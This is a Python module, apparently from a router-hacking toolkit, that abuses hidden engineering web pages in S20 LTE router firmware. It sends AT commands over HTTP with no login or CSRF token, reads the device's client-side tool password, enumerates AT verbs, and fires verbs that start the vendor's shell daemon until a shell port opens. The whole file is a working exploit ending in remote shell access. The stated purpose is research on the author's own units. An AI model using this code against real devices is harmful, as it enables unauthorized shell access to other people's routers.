"""AT over the firmware's hidden engineering web pages - no USB, no login.

Found in the retail S20 rootfs (S20_1.13.6, `/etc_ro/web/`) and probed live on
the DEMO unit. goahead serves two pages that are NOT part of the user UI:

  * ``/export.html`` asks for a tool password, then loads
    ``/export_content.html``.
  * ``/export_content.html`` posts ``goformId=send_at_tools`` with ``url=<AT>``.
    That is the firmware's own AT passthrough over HTTP: the reply is written to
    ``/tmp/at_send.log`` and symlinked to ``/etc_ro/web/data/send_at.html``,
    which is where we read it.

So a unit that exposes this page lets us drive AT from the LAN - no USB cable, no
web login, no CSRF (the page posts neither). That matters because the AT handler
is what starts the vendor's own shell daemon on this family
(:data:`zlts20.atusb.SHELL_VERBS`), so the same plan runs over either transport.

Nothing is assumed per model or build. The surface is probed, an AT command
counts only if the box echoes a reply, and a build without it is reported as
such: the retail unit (box1) serves both pages and answers `send_at_tools`, while
the DEMO unit (box2) serves neither page at all, so this path turns itself off
there and the USB transport takes over.
"""

from __future__ import annotations

from typing import Dict, List, Optional

from .atusb import parse_clac, plan_for

AT_LOG_PATHS = ("/data/send_at.html", "/data/at.html")
EXPORT_PAGES = ("/export.html", "/export_content.html")
EXPORT_INFO_URL = "/export_information.bin"


def _post(client, goform_id: str, **fields) -> Dict:
    """POST one goform, tolerating a dropped connection.

    The AT passthrough closes the connection instead of answering (it has already
    handed the command to the modem), and a build without the handler drops it
    too, so a transport error is data here, not a failure. A CSRF token is only
    added when the session already has one: these pages post none.
    """
    body: Dict = {"isTest": "false", "goformId": goform_id, "multi_data": 1}
    body.update({k: v for k, v in fields.items() if v is not None})
    token = getattr(client, "token", None)
    if token:
        try:
            body["CSRFToken"] = client._csrf()  # noqa: SLF001 - same session
        except Exception:  # noqa: BLE001
            pass
    try:
        r = client.session.post("%s/reqproc/proc_post" % client.base, data=body,
                                timeout=max(client.timeout, 15))
        return {"posted": True, "status": r.status_code, "text": r.text or ""}
    except Exception as e:  # noqa: BLE001 - a closed socket is an expected reply
        return {"posted": False, "status": 0, "text": "", "error": str(e)}


def _get(client, path: str) -> str:
    try:
        r = client.session.get("%s%s" % (client.base, path),
                               timeout=max(client.timeout, 10))
        return r.text or ""
    except Exception:  # noqa: BLE001
        return ""


def tool_password(client) -> str:
    """The engineering page's tool password, as the box reports it.

    The page compares this in the browser, so it is a client-side gate only; the
    value is read from the unit rather than hardcoded.
    """
    try:
        d = client.get("tz_tool_password", multi=True)
    except Exception:  # noqa: BLE001
        return ""
    if isinstance(d, dict):
        return str(d.get("tz_tool_password", "") or "")
    return ""


def present(client) -> Dict:
    """Is the hidden engineering surface on THIS unit, and does it work?

    Reports the pages and the passthrough separately: a build can serve the pages
    (static files copied with the web UI) without implementing the goform behind
    them, which is exactly what the DEMO unit does.
    """
    out: Dict = {"pages": [], "at": False, "export": False,
                 "tool_password": "", "error": ""}
    for path in EXPORT_PAGES:
        body = _get(client, path)
        if body and ("goformId" in body or "submit_ver" in body):
            out["pages"].append(path)
    if not out["pages"]:
        out["error"] = "hidden engineering pages not served on this build"
        return out
    out["tool_password"] = tool_password(client)
    at = send_at(client, "AT")
    out["at"] = bool(at.get("reply"))
    if not out["at"]:
        out["error"] = at.get("error") or "no AT reply (handler absent)"
    r = _post(client, "export_information")
    out["export"] = '"export_information":"success"' in (r.get("text") or "")
    return out


def clean_reply(text: str, command: str = "") -> str:
    """The AT reply from the scratch log, without the echoed command and noise.

    goahead appends each exchange, so the tail after the last echo of `command`
    is the reply we asked for. A missing scratch log is served as the SPA's
    index page (every unknown path redirects to it), so HTML can never be a
    reply: lines that are markup are dropped, which makes a build without the
    handler report "no reply" instead of handing back a web page. Pure, for
    testing.
    """
    if not text:
        return ""
    text = text.replace("\r", "")
    if text.lstrip().startswith("<") or "<!DOCTYPE" in text:
        return ""
    lines = text.split("\n")
    cmd = (command or "").strip().upper()
    if cmd:
        for i in range(len(lines) - 1, -1, -1):
            if lines[i].strip().upper() == cmd:
                lines = lines[i + 1:]
                break
    keep = [ln.strip() for ln in lines if ln.strip() and not ln.strip().startswith("<")]
    keep = [ln for ln in keep if ln not in ("OK", "ERROR")]
    return "\n".join(keep)


def send_at(client, command: str, *, settle: float = 1.5,
            polls: int = 3) -> Dict:
    """Send one AT command through the web passthrough and read its reply.

    The POST often ends with the connection dropped (the handler hands the command
    to the modem and returns nothing), so the reply is read from the scratch log
    the page polls. `settle` is per poll, `polls` bounds the wait.
    """
    import time

    out: Dict = {"ok": False, "command": command, "reply": "", "error": ""}
    cmd = (command or "").strip()
    if not cmd:
        out["error"] = "no command"
        return out
    posted = _post(client, "send_at_tools", url=cmd)
    for _ in range(max(1, polls)):
        time.sleep(settle)
        for path in AT_LOG_PATHS:
            reply = clean_reply(_get(client, path), cmd)
            if reply:
                out["reply"] = reply
                out["ok"] = True
                return out
    out["error"] = posted.get("error") or "no reply in the AT scratch log"
    return out


def scan_verbs(client) -> List[str]:
    """The box's AT command set over the web passthrough (AT+CLAC), or []."""
    r = send_at(client, "AT+CLAC")
    return parse_clac(r.get("reply") or "")


def start_shell(client, host: str, *, source_ip: Optional[str] = None,
                wait: float = 12.0) -> Dict:
    """Start the vendor's shell daemon through the web AT passthrough.

    Same plan as the USB path (:func:`zlts20.atusb.plan_for`): prefer the verbs
    the box advertises, else sweep the known set, then wait for a real port to
    open. Nothing is uploaded and no reboot is involved; on a build that ships
    the daemon this is a live shell with only the firmware's own nv flag touched.
    """
    from .shell import first_open

    out: Dict = {"ok": False, "port": 0, "command": "", "reply": "",
                 "tried": [], "error": "", "verbs": []}
    probe = send_at(client, "AT")
    if not probe.get("ok"):
        out["error"] = ("web AT passthrough not available: %s"
                        % (probe.get("error") or "no reply"))
        return out
    out["verbs"] = scan_verbs(client)
    for command, ports in plan_for(out["verbs"]):
        r = send_at(client, command)
        reply = (r.get("reply") or "").strip()
        out["tried"].append("%s -> %s" % (command, reply or
                                          r.get("error") or "no reply"))
        # An unsupported verb answers +CME ERROR (6003 on this family) and starts
        # nothing, so it must never count as a started daemon.
        if not r.get("ok") or not reply or "+CME ERROR" in reply.upper():
            continue
        out["command"], out["reply"] = command, reply
        import time
        deadline = time.time() + wait
        while time.time() < deadline:
            port = first_open(host, ports, timeout=2.0, source_ip=source_ip)
            if port:
                out.update({"ok": True, "port": port})
                return out
            time.sleep(1.5)
    if not out["error"]:
        out["error"] = "no daemon port opened (this build may ship none)"
    return out
